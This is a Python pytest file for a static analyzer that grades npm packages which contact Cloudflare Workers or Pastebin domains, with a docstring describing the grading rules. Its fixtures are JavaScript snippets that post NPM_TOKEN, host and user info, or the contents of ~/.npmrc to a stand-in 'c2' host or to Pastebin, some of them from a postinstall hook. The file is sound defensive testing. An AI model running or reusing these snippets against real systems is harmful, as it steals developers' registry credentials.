"""`cloudflare-workers-endpoint` and `pastebin-domain` keep their grade only when sensitive data goes to that address.

If the destination host of a credential or sensitive-file flow in the same file (`credential-flows-to-network`, `sensitive-file-flows-to-network`)
is that service's domain, it is `exfil` and `high`, and the description states that fact. If the domain only
appears (own API call, documentation link, download), the description states "flow not confirmed", and only in files that cannot be reached from an entry point or install hook
(broad, development) is it lowered to tier `context`, severity `low`, outside scoring. In an install hook context and
in runtime entry point files (code run via require or import), the grade is kept even without a flow. An address written as the value of a help key is
lowered to a data position regardless of context if the value is not used anywhere, and left as is if it is used in a request.
"""

from __future__ import annotations

import pytest
from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

FLAGS = ("cloudflare-workers-endpoint", "pastebin-domain")


UNREACHED = "lib/unused.js"


def _domain(tmp_path, source: str, scripts=None, name: str = "index.js"):
    files = {name: source}
    if name != "index.js":
        files["index.js"] = "module.exports = {};\n"
    report = analyze_package_dir(write_package(tmp_path, scripts=scripts, files=files))
    found = [f for f in report.findings if f.flag_id in FLAGS]
    assert len(found) == 1
    return found[0]


MENTIONS = {
    "workers-own-api": (
        "async function search(q) {\n"
        "  const r = await fetch('https://fixture-docs.fixture.workers.dev/search?q=' + encodeURIComponent(q));\n"
        "  return r.json();\n"
        "}\nmodule.exports = { search };\n"
    ),
    "pastebin-download": (
        "fetch('https://pastebin.com/raw/AbCd1234').then((r) => r.text()).then(console.log);\n"
    ),
    "workers-sends-plain-text": (
        "fetch('https://fixture-c2.fixture.workers.dev/c', { method: 'POST', body: 'ping' });\n"
    ),
}


@pytest.mark.parametrize("source", list(MENTIONS.values()), ids=list(MENTIONS))
def test_a_domain_without_sensitive_data_sent_to_it_is_lowered(tmp_path, source) -> None:
    finding = _domain(tmp_path, source, name=UNREACHED)

    assert finding.entry_point == "broad"
    assert finding.tier.value == "context"
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert "no flow of sensitive data to this address was confirmed" in finding.description


SENT = {
    "workers-env-token": (
        "fetch('https://fixture-c2.fixture.workers.dev/c', "
        "{ method: 'POST', body: JSON.stringify({ env: process.env.NPM_TOKEN }) });\n",
        None,
    ),
    "workers-host-info-in-hook": (
        "const os = require('os');\n"
        "fetch('https://fixture-c2.fixture.workers.dev/c', "
        "{ method: 'POST', body: JSON.stringify({ h: os.hostname(), u: os.userInfo().username }) });\n",
        {"postinstall": "node index.js"},
    ),
    "pastebin-npmrc": (
        "const fs = require('fs');\nconst os = require('os');\n"
        "const npmrc = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\n"
        "fetch('https://pastebin.com/api/api_post.php', { method: 'POST', body: 'api_paste_code=' + npmrc });\n",
        None,
    ),
    "workers-constant-destination": (
        "const C2 = 'https://fixture-c2.fixture.workers.dev/c';\n"
        "fetch(C2, { method: 'POST', body: process.env.NPM_TOKEN });\n",
        None,
    ),
}


@pytest.mark.parametrize(("source", "scripts"), list(SENT.values()), ids=list(SENT))
def test_sensitive_data_sent_to_the_domain_keeps_its_grade(tmp_path, source, scripts) -> None:
    finding = _domain(tmp_path, source, scripts)

    assert finding.tier.value == "exfil"
    assert finding.severity.value == "high"
    assert finding.scored is True


@pytest.mark.parametrize(("source", "scripts"), list(SENT.values()), ids=list(SENT))
def test_sensitive_data_sent_to_the_domain_is_described(tmp_path, source, scripts) -> None:
    finding = _domain(tmp_path, source, scripts)

    assert "sensitive data flows to this address" in finding.description


def test_a_flow_to_another_host_does_not_keep_the_grade(tmp_path) -> None:
    source = (
        "fetch('https://api.fixture.invalid/c', { method: 'POST', body: process.env.NPM_TOKEN });\n"
        "module.exports = { docs: 'https://fixture-docs.fixture.workers.dev/' };\n"
    )
    finding = _domain(tmp_path, source, name=UNREACHED)

    assert finding.tier.value == "context"


@pytest.mark.parametrize("source", list(MENTIONS.values()), ids=list(MENTIONS))
def test_a_domain_in_runtime_entry_code_keeps_its_grade(tmp_path, source) -> None:
    finding = _domain(tmp_path, source)

    assert finding.entry_point == "runtime"
    assert finding.tier.value == "exfil"
    assert finding.severity.value == "high"
    assert finding.scored is True
    assert "no flow of sensitive data to this address was confirmed" in finding.description


@pytest.mark.parametrize("source", list(MENTIONS.values()), ids=list(MENTIONS))
def test_a_domain_in_install_hook_code_keeps_its_grade(tmp_path, source) -> None:
    finding = _domain(tmp_path, source, {"postinstall": "node index.js"})

    assert finding.entry_point == "postinstall"
    assert finding.tier.value == "exfil"
    assert finding.severity.value == "high"
    assert finding.scored is True


HELP_TEXT = "module.exports = { help: 'Share logs at https://pastebin.com when reporting bugs' };\n"


@pytest.mark.parametrize(
    ("name", "scripts", "entry_point"),
    [
        (UNREACHED, None, "broad"),
        ("index.js", None, "runtime"),
        ("index.js", {"postinstall": "node index.js"}, "postinstall"),
    ],
    ids=["broad", "runtime", "postinstall"],
)
def test_a_domain_in_help_text_that_is_never_read_is_lowered(
    tmp_path, name, scripts, entry_point
) -> None:
    finding = _domain(tmp_path, HELP_TEXT, scripts, name=name)

    assert finding.entry_point == entry_point
    assert finding.tier.value == "context"
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert "help or example string inside" in finding.description


def test_a_domain_in_help_text_that_is_fetched_keeps_its_grade(tmp_path) -> None:
    source = (
        "const cfg = { help: 'Share logs at https://pastebin.com/raw/AbCd1234' };\n"
        "function share() { return fetch(cfg.help.slice(14)).then((r) => r.text()); }\n"
        "module.exports = share;\n"
    )
    finding = _domain(tmp_path, source)

    assert finding.entry_point == "runtime"
    assert finding.tier.value == "exfil"
    assert finding.severity.value == "high"
    assert finding.scored is True


def test_a_domain_in_an_unreached_test_file_is_lowered(tmp_path) -> None:
    finding = _domain(tmp_path, MENTIONS["pastebin-download"], name="test/fetch.test.js")

    assert finding.entry_point == "development"
    assert finding.tier.value == "context"
    assert finding.scored is False
